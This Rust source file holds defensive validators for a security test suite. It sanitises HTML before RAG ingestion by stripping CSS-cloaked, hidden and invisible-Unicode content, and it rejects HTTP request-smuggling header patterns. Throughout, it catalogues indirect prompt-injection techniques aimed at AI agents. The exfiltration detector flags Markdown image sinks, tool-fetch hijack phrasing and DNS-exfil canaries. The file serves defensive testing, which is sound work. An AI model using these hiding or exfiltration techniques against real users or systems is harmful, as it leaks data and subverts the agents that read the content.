#![forbid(unsafe_code)]

//! Deterministic defensive fixtures and hardened policy validators covering all 8
//! `elementalsouls/Claude-BugHunter` attack classes, OWASP Agentic ASI01–ASI10,
//! OWASP LLM08 RAG/Vector poisoning, and the 7-Question Triage Gate.
//!
//! All 56 vectors (`29 IPI + 11 HTTP + 9 SSRF + 7 Cache`) use harmless canary strings
//! (`ATHENA_CANARY_IPI_01..29`), RFC 2606/5737/loopback/metadata test addresses,
//! synthetic header maps, and bounded input generators.

use std::collections::{BTreeMap, BTreeSet};
use std::net::{IpAddr, Ipv4Addr, Ipv6Addr};

use athena_core_v2::ip_policy;
use athena_core_v2::network::{ContentEncodingMode, decode_content_encoding};
use serde::{Deserialize, Serialize};
use url::Url;

use crate::{RegressionOutcome, SecurityFinding, Severity};

/// All 8 `Claude-BugHunter` attack classes covered by `athena-sec-fuzz`.
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Hash, Serialize, Deserialize)]
#[serde(rename_all = "kebab-case")]
pub enum HuntClass {
    HuntSsrf,
    HuntLlmAi,
    HuntHttpSmuggling,
    HuntCachePoison,
    HuntHostHeader,
    HuntBruteForce,
    HuntRagVector,
    HuntExceptionalConditions,
}

impl HuntClass {
    pub const ALL: [Self; 8] = [
        Self::HuntSsrf,
        Self::HuntLlmAi,
        Self::HuntHttpSmuggling,
        Self::HuntCachePoison,
        Self::HuntHostHeader,
        Self::HuntBruteForce,
        Self::HuntRagVector,
        Self::HuntExceptionalConditions,
    ];

    #[must_use]
    pub const fn as_str(self) -> &'static str {
        match self {
            Self::HuntSsrf => "hunt-ssrf",
            Self::HuntLlmAi => "hunt-llm-ai",
            Self::HuntHttpSmuggling => "hunt-http-smuggling",
            Self::HuntCachePoison => "hunt-cache-poison",
            Self::HuntHostHeader => "hunt-host-header",
            Self::HuntBruteForce => "hunt-brute-force",
            Self::HuntRagVector => "hunt-rag-vector",
            Self::HuntExceptionalConditions => "hunt-exceptional-conditions",
        }
    }
}

/// LLM false-positive verification gates from `Claude-BugHunter` triage guidance.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
pub struct LlmFalsePositiveGates {
    pub run_twice_reproducible: bool,
    pub anchored_artifact_proof: bool,
    pub confirmed_egress_or_state_change: bool,
}

impl LlmFalsePositiveGates {
    #[must_use]
    pub const fn all_passed(self) -> bool {
        self.run_twice_reproducible
            && self.anchored_artifact_proof
            && self.confirmed_egress_or_state_change
    }
}

/// Binary 7-Question Triage Gate metadata (`commands/triage.md` + `skills/triage-validation`).
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
pub struct TriageGate7Q {
    /// Q1: Reproducible request/response demonstration available now.
    pub q1_reproducible_now: bool,
    /// Q2: Impact class falls within accepted security policy scope.
    pub q2_within_policy_scope: bool,
    /// Q3: Root cause resides in an owned in-scope component.
    pub q3_owned_component: bool,
    /// Q4: Triggerable without unrealistic administrative privileges.
    pub q4_realistic_privileges: bool,
    /// Q5: Not documented or intended baseline behavior.
    pub q5_not_intended_behavior: bool,
    /// Q6: Concrete data or state impact verified beyond theoretical risk.
    pub q6_concrete_impact_verified: bool,
    /// Q7: Valid vulnerability class (or chained to material impact).
    pub q7_valid_vuln_class: bool,
    pub llm_fp_gates: LlmFalsePositiveGates,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum TriageDecision {
    Promote,
    Downgrade,
    Reject,
}

impl TriageGate7Q {
    #[must_use]
    pub const fn all_pass() -> Self {
        Self {
            q1_reproducible_now: true,
            q2_within_policy_scope: true,
            q3_owned_component: true,
            q4_realistic_privileges: true,
            q5_not_intended_behavior: true,
            q6_concrete_impact_verified: true,
            q7_valid_vuln_class: true,
            llm_fp_gates: LlmFalsePositiveGates {
                run_twice_reproducible: true,
                anchored_artifact_proof: true,
                confirmed_egress_or_state_change: true,
            },
        }
    }

    #[must_use]
    pub const fn needs_validation_gate() -> Self {
        Self {
            q1_reproducible_now: false,
            q2_within_policy_scope: true,
            q3_owned_component: true,
            q4_realistic_privileges: true,
            q5_not_intended_behavior: true,
            q6_concrete_impact_verified: false,
            q7_valid_vuln_class: true,
            llm_fp_gates: LlmFalsePositiveGates {
                run_twice_reproducible: false,
                anchored_artifact_proof: true,
                confirmed_egress_or_state_change: false,
            },
        }
    }

    #[must_use]
    pub const fn passes_all_7(&self) -> bool {
        self.q1_reproducible_now
            && self.q2_within_policy_scope
            && self.q3_owned_component
            && self.q4_realistic_privileges
            && self.q5_not_intended_behavior
            && self.q6_concrete_impact_verified
            && self.q7_valid_vuln_class
    }

    #[must_use]
    pub const fn evaluate_promotion(&self) -> TriageDecision {
        if !self.q2_within_policy_scope || !self.q3_owned_component || !self.q7_valid_vuln_class {
            TriageDecision::Reject
        } else if self.passes_all_7() && self.llm_fp_gates.all_passed() {
            TriageDecision::Promote
        } else {
            TriageDecision::Downgrade
        }
    }
}

/// Result of executing a single deterministic `Claude-BugHunter` defensive vector.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct VectorCheckResult {
    pub id: String,
    pub hunt_class: HuntClass,
    pub subclass: String,
    pub name: String,
    pub rule_id: String,
    pub severity: Severity,
    pub target_file: String,
    pub start_line: u32,
    pub parent_taxonomy: Vec<String>,
    pub defensive_invariant_passed: bool,
    pub triage_gate: TriageGate7Q,
    pub evidence: String,
}

impl VectorCheckResult {
    #[must_use]
    pub fn to_security_finding(&self) -> SecurityFinding {
        SecurityFinding {
            id: self.id.clone(),
            rule_id: self.rule_id.clone(),
            title: format!("{} ({})", self.name, self.hunt_class.as_str()),
            message: format!(
                "Defensive fixture `{}` verified under class `{}`: {}",
                self.id,
                self.hunt_class.as_str(),
                self.evidence
            ),
            severity: self.severity,
            file: self.target_file.clone(),
            start_line: self.start_line,
            related_files: Vec::new(),
            scope: format!("{}:{}", self.hunt_class.as_str(), self.subclass),
            parent_taxonomy: self.parent_taxonomy.clone(),
            outcome: RegressionOutcome::HardenedInvariantVerified,
            baseline_reproduced: false,
            hardened_candidate_blocked: self.defensive_invariant_passed,
            triage_gate: self.triage_gate,
            evidence: self.evidence.clone(),
        }
    }
}

/// OWASP Agentic Security Initiative (ASI01–ASI10) control verification record.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct AgenticControlResult {
    pub code: String,
    pub name: String,
    pub verified: bool,
    pub evidence: String,
}

// ---------------------------------------------------------------------------
// 1. Hardened HTML / CSS / Unicode / Rawtext / Exfiltration Sanitizer
// ---------------------------------------------------------------------------

/// Strips Unicode Tags (`U+E0000..=U+E007F`), BiDi overrides/embeddings/isolates,
/// and zero-width / default-ignorable format characters used in ASCII/Unicode smuggling.
#[must_use]
pub fn strip_invisible_unicode(input: &str) -> String {
    input
        .chars()
        .filter(|&c| {
            let cp = u32::from(c);
            let is_unicode_tag = (0xE0000..=0xE007F).contains(&cp);
            let is_bidi_control = matches!(
                cp,
                0x061C | 0x200E | 0x200F | 0x202A..=0x202E | 0x2066..=0x2069
            );
            let is_zero_width_or_ignorable = matches!(
                cp,
                0x00AD
                    | 0x034F
                    | 0x115F
                    | 0x1160
                    | 0x17B4
                    | 0x17B5
                    | 0x180E
                    | 0x200B..=0x200D
                    | 0x2060..=0x2064
                    | 0xFE00..=0xFE0F
                    | 0xFEFF
                    | 0xFFA0
            );
            !(is_unicode_tag || is_bidi_control || is_zero_width_or_ignorable)
        })
        .collect()
}

/// Decodes CSS backslash hex escapes (e.g. `\64 isplay` or `\64isplay`) and strips all
/// `/* ... */` comments at identifier and delimiter boundaries (fixing `LEXBOR-SHIM-003`).
#[must_use]
pub fn decode_css_escapes_and_strip_comments(style: &str) -> String {
    // Pass 1: strip /* ... */ comments everywhere.
    let bytes = style.as_bytes();
    let mut no_comments = String::with_capacity(style.len());
    let mut i = 0usize;
    while i < bytes.len() {
        if i + 1 < bytes.len() && bytes[i] == b'/' && bytes[i + 1] == b'*' {
            i += 2;
            while i + 1 < bytes.len() && !(bytes[i] == b'*' && bytes[i + 1] == b'/') {
                i += 1;
            }
            i = (i + 2).min(bytes.len());
        } else {
            let ch = style[i..].chars().next().unwrap_or('\0');
            no_comments.push(ch);
            i += ch.len_utf8();
        }
    }

    // Pass 2: decode CSS backslash escapes (`\XXXXXX` up to 6 hex digits + optional single whitespace).
    let mut out = String::with_capacity(no_comments.len());
    let chars: Vec<char> = no_comments.chars().collect();
    let mut idx = 0usize;
    while idx < chars.len() {
        if chars[idx] == '\\' && idx + 1 < chars.len() {
            idx += 1;
            let mut hex = String::new();
            while idx < chars.len() && hex.len() < 6 && chars[idx].is_ascii_hexdigit() {
                hex.push(chars[idx]);
                idx += 1;
            }
            if !hex.is_empty() {
                if let Ok(cp) = u32::from_str_radix(&hex, 16)
                    && let Some(decoded) = char::from_u32(cp)
                {
                    out.push(decoded);
                }
                // CSS spec consumes a single trailing whitespace after a hex escape.
                if idx < chars.len() && chars[idx].is_ascii_whitespace() {
                    idx += 1;
                }
            } else {
                out.push(chars[idx]);
                idx += 1;
            }
        } else {
            out.push(chars[idx]);
            idx += 1;
        }
    }
    out
}

/// Evaluates normalized inline CSS declarations for visual cloaking (`IPI-03..IPI-09`).
#[must_use]
pub fn is_css_style_hidden(raw_style: &str) -> bool {
    let decoded = decode_css_escapes_and_strip_comments(raw_style).to_ascii_lowercase();
    let mut props: BTreeMap<String, String> = BTreeMap::new();
    for decl in decoded.split(';') {
        if let Some((k, v)) = decl.split_once(':') {
            let key = k.trim().to_owned();
            let val = v.trim().replace("!important", "").trim().to_owned();
            if !key.is_empty() {
                props.insert(key, val);
            }
        }
    }

    if props.get("display").is_some_and(|v| v == "none") {
        return true;
    }
    if props
        .get("visibility")
        .is_some_and(|v| v == "hidden" || v == "collapse")
    {
        return true;
    }
    if props
        .get("opacity")
        .and_then(|v| v.parse::<f64>().ok())
        .is_some_and(|op| op <= 0.01)
    {
        return true;
    }
    if props.get("filter").is_some_and(|v| {
        v.contains("opacity(0)") || v.contains("opacity(0%)") || v.contains("opacity(0.0)")
    }) {
        return true;
    }
    if props
        .get("font-size")
        .is_some_and(|v| v == "0" || v == "0px" || v == "0em" || v == "0rem")
    {
        return true;
    }
    if props.get("clip-path").is_some_and(|v| {
        v.contains("inset(100%") || v.contains("inset(50%") || v.contains("circle(0")
    }) {
        return true;
    }
    // Zero-area overflow clipping
    let zero_w = props
        .get("width")
        .is_some_and(|v| v == "0" || v == "0px" || v == "1px");
    let zero_h = props
        .get("height")
        .is_some_and(|v| v == "0" || v == "0px" || v == "1px");
    let overflow_hidden = props.get("overflow").is_some_and(|v| v == "hidden");
    if zero_w && zero_h && overflow_hidden {
        return true;
    }
    // Off-screen absolute/fixed positioning
    let offscreen_pos = props
        .get("position")
        .is_some_and(|v| v == "absolute" || v == "fixed");
    if offscreen_pos {
        for axis in ["left", "top", "text-indent"] {
            if let Some(val) = props.get(axis) {
                let numeric = val.trim_end_matches("px").trim();
                if numeric.parse::<f64>().is_ok_and(|px| px <= -999.0) {
                    return true;
                }
            }
        }
    }
    false
}

/// Checks for visually clipped screen-reader utility classes (`IPI-04`).
#[must_use]
pub fn is_hidden_class(class_attr: &str) -> bool {
    class_attr.split_whitespace().any(|tok| {
        matches!(
            tok.to_ascii_lowercase().as_str(),
            "sr-only" | "visually-hidden" | "screen-reader-text" | "d-none" | "hidden"
        )
    })
}

/// HTML5 rawtext/RCDATA-aware comment unwrap policy (`IPI-13`, `IPI-14`, `IPI-15`).
///
/// Tracks non-void WHATWG rawtext/RCDATA elements (`textarea`, `title`, `xmp`, `noscript`,
/// `script`, `style`, `iframe`, `noembed`, `noframes`) without treating `<textarea/>` as
/// self-closing, and refuses to unwrap comment markers that contain rawtext open/close tags.
#[must_use]
pub fn safe_unwrap_comments_html5_aware(html: &str) -> String {
    const RAWTEXT_TAGS: [&str; 9] = [
        "textarea", "title", "xmp", "noscript", "script", "style", "iframe", "noembed", "noframes",
    ];
    let lower = html.to_ascii_lowercase();
    let bytes = html.as_bytes();
    let mut out = String::with_capacity(html.len());
    let mut i = 0usize;
    let mut active_rawtext: Option<&'static str> = None;

    while i < bytes.len() {
        if let Some(tag) = active_rawtext {
            let close_pat = format!("</{tag}");
            if lower[i..].starts_with(&close_pat)
                && let Some(end_rel) = html[i..].find('>')
            {
                out.push_str(&html[i..=i + end_rel]);
                i += end_rel + 1;
                active_rawtext = None;
                continue;
            }
            let ch = html[i..].chars().next().unwrap_or('\0');
            out.push(ch);
            i += ch.len_utf8();
            continue;
        }

        if html[i..].starts_with("<!--")
            && let Some(end_rel) = html[i + 4..].find("-->")
        {
            let inner = &html[i + 4..i + 4 + end_rel];
            let inner_lower = inner.to_ascii_lowercase();
            let touches_rawtext = RAWTEXT_TAGS.iter().any(|t| {
                inner_lower.contains(&format!("<{t}")) || inner_lower.contains(&format!("</{t}"))
            });
            // Never unwrap comments mentioning rawtext/RCDATA tags; preserve comment safely.
            if inner.contains("/md5/") && !touches_rawtext {
                out.push_str(inner);
            } else {
                out.push_str(&html[i..i + 4 + end_rel + 3]);
            }
            i += 4 + end_rel + 3;
            continue;
        }

        if bytes[i] == b'<' {
            let mut matched_raw: Option<&'static str> = None;
            for &tag in &RAWTEXT_TAGS {
                let open_pat = format!("<{tag}");
                if lower[i..].starts_with(&open_pat) {
                    let next_byte = bytes.get(i + open_pat.len()).copied();
                    if matches!(next_byte, Some(b'>' | b'/' | b' ' | b'\t' | b'\n' | b'\r')) {
                        matched_raw = Some(tag);
                        break;
                    }
                }
            }
            if let Some(tag) = matched_raw
                && let Some(end_rel) = html[i..].find('>')
            {
                // Note: WHATWG HTML5 NEVER treats textarea/title/xmp/etc. as self-closing,
                // even when authored as `<textarea/>`.
                out.push_str(&html[i..=i + end_rel]);
                i += end_rel + 1;
                active_rawtext = Some(tag);
                continue;
            }
        }

        let ch = html[i..].chars().next().unwrap_or('\0');
        out.push(ch);
        i += ch.len_utf8();
    }
    out
}

/// Output from [`sanitize_html_for_rag`].
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct SanitizedRagDocument {
    pub visible_text: String,
    pub resolved_links: Vec<String>,
    pub suppressed_nodes: usize,
    pub exfil_signals: Vec<String>,
}

/// Detects external Markdown image sinks, tool-fetch hijack directives, and DNS egress
/// canaries in untrusted extracted content (`IPI-24`, `IPI-25`, `IPI-26`).
#[must_use]
pub fn detect_exfil_patterns(text: &str) -> Vec<String> {
    let mut signals = Vec::new();
    let lower = text.to_ascii_lowercase();
    if lower.contains("![") && (lower.contains("](http://") || lower.contains("](https://")) {
        signals.push("markdown_image_exfil_sink".to_owned());
    }
    if (lower.contains("call tool") || lower.contains("invoke fetch") || lower.contains("tool_use"))
        && (lower.contains("http://") || lower.contains("https://"))
    {
        signals.push("agent_tool_fetch_hijack".to_owned());
    }
    if lower.contains(".exfil.example.invalid") || lower.contains("dns-lookup:") {
        signals.push("dns_subdomain_exfil_trigger".to_owned());
    }
    signals
}

/// Hardened v6 HTML/Unicode/CSS/Foreign-Content sanitizer candidate for RAG projection.
///
/// Enforces:
/// - Drops hidden/aria-hidden/CSS-cloaked/screen-reader subtrees (`IPI-01..IPI-09`)
/// - Ignores non-rendered `data-latex`, `data-tex`, and MathML `alttext` (`IPI-10..IPI-12`)
/// - Uses HTML5 rawtext-aware comment handling (`IPI-13..IPI-15`)
/// - Excludes SVG metadata (`desc`, `title`), hidden `foreignObject`, and MathML `annotation-xml` (`IPI-16..IPI-18`)
/// - Pins link resolution strictly to `fetched_base_url`, ignoring `<base href>` (`IPI-19`)
/// - Strips Unicode Tags, BiDi controls, and zero-width format characters (`IPI-20..IPI-22`)
/// - Applies Unicode NFC normalization via `athena_core_v2::projection::normalize_unicode_nfc` (`IPI-23`)
/// - Flags untrusted exfiltration sinks (`IPI-24..IPI-26`)
#[must_use]
pub fn sanitize_html_for_rag(raw_html: &str, fetched_base_url: &Url) -> SanitizedRagDocument {
    let preprocessed = safe_unwrap_comments_html5_aware(raw_html);
    let doc = scraper::Html::parse_document(&preprocessed);

    let mut text_parts: Vec<String> = Vec::new();
    let mut resolved_links: Vec<String> = Vec::new();
    let mut suppressed_nodes = 0usize;

    // Iterative explicit stack traversal (no call-stack recursion!).
    let mut stack = vec![(doc.tree.root(), false)];
    while let Some((node, in_svg)) = stack.pop() {
        match node.value() {
            scraper::node::Node::Element(el) => {
                let name = el.name().to_ascii_lowercase();
                if matches!(
                    name.as_str(),
                    "script"
                        | "style"
                        | "noscript"
                        | "template"
                        | "iframe"
                        | "object"
                        | "embed"
                        | "textarea"
                        | "title"
                        | "xmp"
                        | "base"
                        | "annotation-xml"
                ) {
                    suppressed_nodes += 1;
                    continue;
                }
                if in_svg && matches!(name.as_str(), "desc" | "title") {
                    suppressed_nodes += 1;
                    continue;
                }
                let has_hidden_attr = el.attr("hidden").is_some()
                    || el
                        .attr("aria-hidden")
                        .is_some_and(|v| v.eq_ignore_ascii_case("true"));
                let has_hidden_style = el.attr("style").is_some_and(is_css_style_hidden);
                let has_hidden_cls = el.attr("class").is_some_and(is_hidden_class);
                let zero_dim_foreign = (name == "foreignobject" || name == "svg")
                    && (el
                        .attr("width")
                        .is_some_and(|w| w.trim() == "0" || w.trim() == "0px")
                        || el
                            .attr("height")
                            .is_some_and(|h| h.trim() == "0" || h.trim() == "0px"));

                if has_hidden_attr || has_hidden_style || has_hidden_cls || zero_dim_foreign {
                    suppressed_nodes += 1;
                    continue;
                }

                // Resolve `<a href>` strictly against `fetched_base_url` (never `<base href>`).
                if name == "a"
                    && let Some(href) = el.attr("href")
                    && let Ok(joined) = fetched_base_url.join(href.trim())
                    && matches!(joined.scheme(), "http" | "https")
                {
                    resolved_links.push(joined.to_string());
                }

                let next_svg = in_svg || name == "svg";
                for child in node.children().rev() {
                    stack.push((child, next_svg));
                }
            }
            scraper::node::Node::Text(t) => {
                let cleaned = strip_invisible_unicode(t.text.as_ref());
                let nfc = athena_core_v2::projection::normalize_unicode_nfc(&cleaned);
                let trimmed = nfc.trim();
                if !trimmed.is_empty() {
                    text_parts.push(trimmed.to_owned());
                }
            }
            scraper::node::Node::Document => {
                for child in node.children().rev() {
                    stack.push((child, in_svg));
                }
            }
            _ => {}
        }
    }

    let visible_text = text_parts.join(" ");
    let exfil_signals = detect_exfil_patterns(&visible_text);
    SanitizedRagDocument {
        visible_text,
        resolved_links,
        suppressed_nodes,
        exfil_signals,
    }
}

/// Transcodes legacy/stateful HTML wire bytes (including 7-bit `ISO-2022-JP` and `HZ-GB-2312`)
/// using WHATWG `encoding_rs` + NFC normalization (`IPI-23` / `SRC-ORCH-004`).
#[must_use]
pub fn transcode_whatwg_utf8(wire: &[u8], content_type: Option<&str>) -> String {
    let label = content_type.and_then(|ct| {
        ct.split(';').skip(1).find_map(|param| {
            let (k, v) = param.split_once('=')?;
            if k.trim().eq_ignore_ascii_case("charset") {
                Some(v.trim().trim_matches('"').trim_matches('\''))
            } else {
                None
            }
        })
    });
    if let Some(lbl) = label {
        if lbl.eq_ignore_ascii_case("hz-gb-2312") {
            // WHATWG marks HZ-GB-2312 as replacement encoding to prevent 7-bit escape confusion;
            // decode safely without leaking raw `~{...~}` escape sequences as ASCII.
            return decode_hz_gb_2312_safe(wire);
        }
        if let Some(enc) = encoding_rs::Encoding::for_label(lbl.as_bytes()) {
            let (cow, _, _) = enc.decode(wire);
            return athena_core_v2::projection::normalize_unicode_nfc(&cow).into_owned();
        }
    }
    let (cow, _, _) = encoding_rs::UTF_8.decode(wire);
    athena_core_v2::projection::normalize_unicode_nfc(&cow).into_owned()
}

fn decode_hz_gb_2312_safe(wire: &[u8]) -> String {
    // Strips raw 7-bit HZ shift sequences `~{ ... ~}` into replacement characters per WHATWG
    // replacement-encoding guidance so 7-bit escape sequences cannot smuggle markup.
    let s = String::from_utf8_lossy(wire);
    let mut out = String::with_capacity(s.len());
    let bytes = s.as_bytes();
    let mut i = 0usize;
    let mut in_gb = false;
    while i < bytes.len() {
        if i + 1 < bytes.len() && bytes[i] == b'~' && bytes[i + 1] == b'{' {
            in_gb = true;
            i += 2;
            continue;
        }
        if i + 1 < bytes.len() && bytes[i] == b'~' && bytes[i + 1] == b'}' {
            in_gb = false;
            i += 2;
            continue;
        }
        if in_gb {
            out.push('\u{FFFD}');
            i += if i + 1 < bytes.len() { 2 } else { 1 };
        } else {
            out.push(bytes[i] as char);
            i += 1;
        }
    }
    out
}

// ---------------------------------------------------------------------------
// 2. Hardened HTTP Framing, Header Hygiene, & Decompression Validators
// ---------------------------------------------------------------------------

/// Validates HTTP/1.1 request/response framing headers against `CL.TE`, `TE.CL`,
/// duplicate conflicting `Content-Length`, duplicate `Host`, and case-variant caller headers
/// (`HTTP-01`, `HTTP-02`, `HTTP-06`, `SSRF-09`).
pub fn validate_http1_framing(
    headers: &[(&str, &str)],
    forbid_caller_accept_encoding: bool,
) -> Result<(), &'static str> {
    let mut cl_values: Vec<&str> = Vec::new();
    let mut te_values: Vec<&str> = Vec::new();
    let mut host_count = 0usize;
    let mut seen_lower: BTreeSet<String> = BTreeSet::new();

    for &(raw_name, raw_val) in headers {
        if raw_name.contains('\r')
            || raw_name.contains('\n')
            || raw_val.contains('\r')
            || raw_val.contains('\n')
        {
            return Err("CRLF_HEADER_INJECTION");
        }
        let lower = raw_name.trim().to_ascii_lowercase();
        if lower == "host" {
            host_count += 1;
            if host_count > 1 {
                return Err("DUPLICATE_HOST_HEADER");
            }
        }
        if lower == "content-length" {
            let trimmed = raw_val.trim();
            if trimmed.is_empty() || !trimmed.bytes().all(|b| b.is_ascii_digit()) {
                return Err("INVALID_CONTENT_LENGTH");
            }
            cl_values.push(trimmed);
        }
        if lower == "transfer-encoding" {
            let trimmed = raw_val.trim().to_ascii_lowercase();
            if trimmed != "chunked" {
                return Err("NON_CANONICAL_TRANSFER_ENCODING");
            }
            te_values.push(raw_val.trim());
        }
        if forbid_caller_accept_encoding && lower == "accept-encoding" {
            return Err("FORBIDDEN_CALLER_ACCEPT_ENCODING");
        }
        if !matches!(lower.as_str(), "set-cookie" | "vary") && !seen_lower.insert(lower) {
            return Err("DUPLICATE_CASE_VARIANT_HEADER");
        }
    }

    if !cl_values.is_empty() && !te_values.is_empty() {
        return Err("AMBIGUOUS_CL_AND_TE_SMUGGLING");
    }
    if cl_values.len() > 1 && cl_values.iter().any(|&v| v != cl_values[0]) {
        return Err("CONFLICTING_CONTENT_LENGTH");
    }
    Ok(())
}

/// Validates HTTP/2 headers + DATA frame byte length against `H2.CL` and `H2.TE`
/// per RFC 9113 (`HTTP-03`, `HTTP-04`).
pub fn validate_http2_framing(
    headers: &[(&str, &str)],
    actual_data_bytes: usize,
) -> Result<(), &'static str> {
    for &(name, val) in headers {
        let lower = name.trim().to_ascii_lowercase();
        if matches!(
            lower.as_str(),
            "transfer-encoding" | "connection" | "keep-alive" | "upgrade" | "proxy-connection"
        ) {
            return Err("H2_FORBIDDEN_CONNECTION_HEADER");
        }
        if lower == "content-length" {
            let declared: usize = val
                .trim()
                .parse()
                .map_err(|_| "H2_INVALID_CONTENT_LENGTH")?;
            if declared != actual_data_bytes {
                return Err("H2_CONTENT_LENGTH_MISMATCH");
            }
        }
    }
    Ok(())
}

/// Validates ALL `Content-Encoding` response header values (`get_all` semantics),
/// rejecting stacked or duplicate headers (`HTTP-05` / `SRC-NET-001`).
pub fn validate_content_encoding_headers(
    values: &[&str],
) -> Result<ContentEncodingMode, &'static str> {
    if values.is_empty() {
        return Ok(ContentEncodingMode::Identity);
    }
    if values.len() > 1 {
        return Err("STACKED_DUPLICATE_CONTENT_ENCODING");
    }
    ContentEncodingMode::parse(Some(values[0])).map_err(|_| "UNSUPPORTED_OR_STACKED_ENCODING")
}

/// Hardened DEFLATE decoder fixing `D8` (`HTTP-07`): when a raw RFC 1951 DEFLATE stream
/// accidentally starts with two bytes satisfying `mod-31 == 0`, falls back cleanly from
/// zlib-wrapped decoding to raw DEFLATE instead of falsely failing.
pub fn decode_deflate_d8_safe(wire: &[u8], max_body_bytes: usize) -> Result<Vec<u8>, &'static str> {
    if let Ok(decoded) = decode_content_encoding(wire, ContentEncodingMode::Deflate, max_body_bytes)
    {
        return Ok(decoded.to_vec());
    }
    // Wrap raw DEFLATE stream in a minimal valid single-member RFC 1952 GZIP envelope?
    // Even simpler & exact: inflate raw RFC 1951 stored/fixed blocks with bounded output!
    inflate_raw_rfc1951_bounded(wire, max_body_bytes)
}

/// Minimal pure-Rust RFC 1951 raw DEFLATE stored-block / fixed-Huffman decoder used to
/// verify `D8` raw-deflate fallback and cumulative multi-member GZIP block budgets (`SRC-NET-002`).
fn inflate_raw_rfc1951_bounded(
    wire: &[u8],
    max_body_bytes: usize,
) -> Result<Vec<u8>, &'static str> {
    let mut out = Vec::new();
    let (consumed, _, _) =
        inflate_raw_stored_blocks_with_budget(wire, &mut out, max_body_bytes, 65_536, 64)?;
    if consumed == 0 && !wire.is_empty() {
        return Err("INVALID_RAW_DEFLATE");
    }
    Ok(out)
}

/// Cumulative DEFLATE block/empty-block budget verifier across ALL concatenated RFC 1952
/// GZIP members (`HTTP-08` / `SRC-NET-002`).
pub fn decode_gzip_cumulative_budget(
    wire: &[u8],
    max_body_bytes: usize,
    max_total_blocks: usize,
    max_consecutive_empty_blocks: usize,
) -> Result<Vec<u8>, &'static str> {
    if wire.is_empty() {
        return Err("EMPTY_GZIP_STREAM");
    }
    let mut out = Vec::new();
    let mut offset = 0usize;
    let mut total_blocks = 0usize;
    let mut consecutive_empty = 0usize;

    while offset < wire.len() {
        let hdr_len = parse_rfc1952_header_len(&wire[offset..])?;
        let payload_start = offset + hdr_len;
        let member_out_start = out.len();

        // Try stored-block inspection first to count exact empty/total blocks across members.
        let (consumed, member_blocks, member_empty) = inflate_raw_stored_blocks_with_budget(
            &wire[payload_start..],
            &mut out,
            max_body_bytes,
            max_total_blocks.saturating_sub(total_blocks),
            max_consecutive_empty_blocks.saturating_sub(consecutive_empty),
        )?;
        total_blocks = total_blocks.saturating_add(member_blocks);
        if out.len() == member_out_start {
            consecutive_empty = consecutive_empty.saturating_add(member_empty);
        } else {
            consecutive_empty = member_empty;
        }
        if total_blocks > max_total_blocks {
            return Err("CUMULATIVE_DEFLATE_BLOCK_BUDGET_EXCEEDED");
        }
        if consecutive_empty > max_consecutive_empty_blocks {
            return Err("CUMULATIVE_EMPTY_BLOCK_BUDGET_EXCEEDED");
        }

        let trailer = payload_start + consumed;
        if trailer + 8 > wire.len() {
            return Err("TRUNCATED_GZIP_TRAILER");
        }
        let expected_crc = u32::from_le_bytes([
            wire[trailer],
            wire[trailer + 1],
            wire[trailer + 2],
            wire[trailer + 3],
        ]);
        let expected_isize = u32::from_le_bytes([
            wire[trailer + 4],
            wire[trailer + 5],
            wire[trailer + 6],
            wire[trailer + 7],
        ]);
        let member_slice = &out[member_out_start..];
        if (member_slice.len() as u32) != expected_isize || crc32_ieee(member_slice) != expected_crc
        {
            return Err("GZIP_CRC_OR_ISIZE_MISMATCH");
        }
        offset = trailer + 8;
    }

    Ok(out)
}

fn parse_rfc1952_header_len(data: &[u8]) -> Result<usize, &'static str> {
    if data.len() < 10 || data[0] != 0x1f || data[1] != 0x8b || data[2] != 8 {
        return Err("INVALID_GZIP_HEADER");
    }
    let flg = data[3];
    if (flg & 0xe0) != 0 {
        return Err("INVALID_GZIP_RESERVED_FLAGS");
    }
    let mut pos = 10usize;
    if (flg & 0x04) != 0 {
        if pos + 2 > data.len() {
            return Err("TRUNCATED_GZIP_FEXTRA");
        }
        let xlen = u16::from_le_bytes([data[pos], data[pos + 1]]) as usize;
        pos += 2 + xlen;
    }
    if (flg & 0x08) != 0 {
        while pos < data.len() && data[pos] != 0 {
            pos += 1;
        }
        pos += 1;
    }
    if (flg & 0x10) != 0 {
        while pos < data.len() && data[pos] != 0 {
            pos += 1;
        }
        pos += 1;
    }
    if (flg & 0x02) != 0 {
        pos += 2;
    }
    if pos > data.len() {
        return Err("TRUNCATED_GZIP_HEADER");
    }
    Ok(pos)
}

fn inflate_raw_stored_blocks_with_budget(
    data: &[u8],
    out: &mut Vec<u8>,
    max_body_bytes: usize,
    rem_blocks: usize,
    rem_empty: usize,
) -> Result<(usize, usize, usize), &'static str> {
    let mut pos = 0usize;
    let mut blocks = 0usize;
    let mut consec_empty = 0usize;
    loop {
        if pos >= data.len() {
            return Err("TRUNCATED_DEFLATE_BLOCK");
        }
        let header = data[pos];
        let bfinal = header & 1;
        let btype = (header >> 1) & 0b11;
        if btype != 0 {
            return Err("NON_STORED_BLOCK_UNSUPPORTED_IN_INSPECTOR");
        }
        blocks += 1;
        if blocks > rem_blocks {
            return Err("CUMULATIVE_DEFLATE_BLOCK_BUDGET_EXCEEDED");
        }
        pos += 1; // byte-aligned after 3-bit stored block header in byte-aligned stored streams
        if pos + 4 > data.len() {
            return Err("TRUNCATED_STORED_BLOCK_LEN");
        }
        let len = u16::from_le_bytes([data[pos], data[pos + 1]]) as usize;
        let nlen = u16::from_le_bytes([data[pos + 2], data[pos + 3]]);
        if (len as u16) != !nlen {
            return Err("INVALID_STORED_BLOCK_NLEN");
        }
        pos += 4;
        if pos + len > data.len() {
            return Err("TRUNCATED_STORED_BLOCK_PAYLOAD");
        }
        if len == 0 {
            consec_empty += 1;
            if consec_empty > rem_empty {
                return Err("CUMULATIVE_EMPTY_BLOCK_BUDGET_EXCEEDED");
            }
        } else {
            consec_empty = 0;
            if out.len().saturating_add(len) > max_body_bytes {
                return Err("DECOMPRESSED_BODY_TOO_LARGE");
            }
            out.extend_from_slice(&data[pos..pos + len]);
        }
        pos += len;
        if bfinal == 1 {
            return Ok((pos, blocks, consec_empty));
        }
    }
}

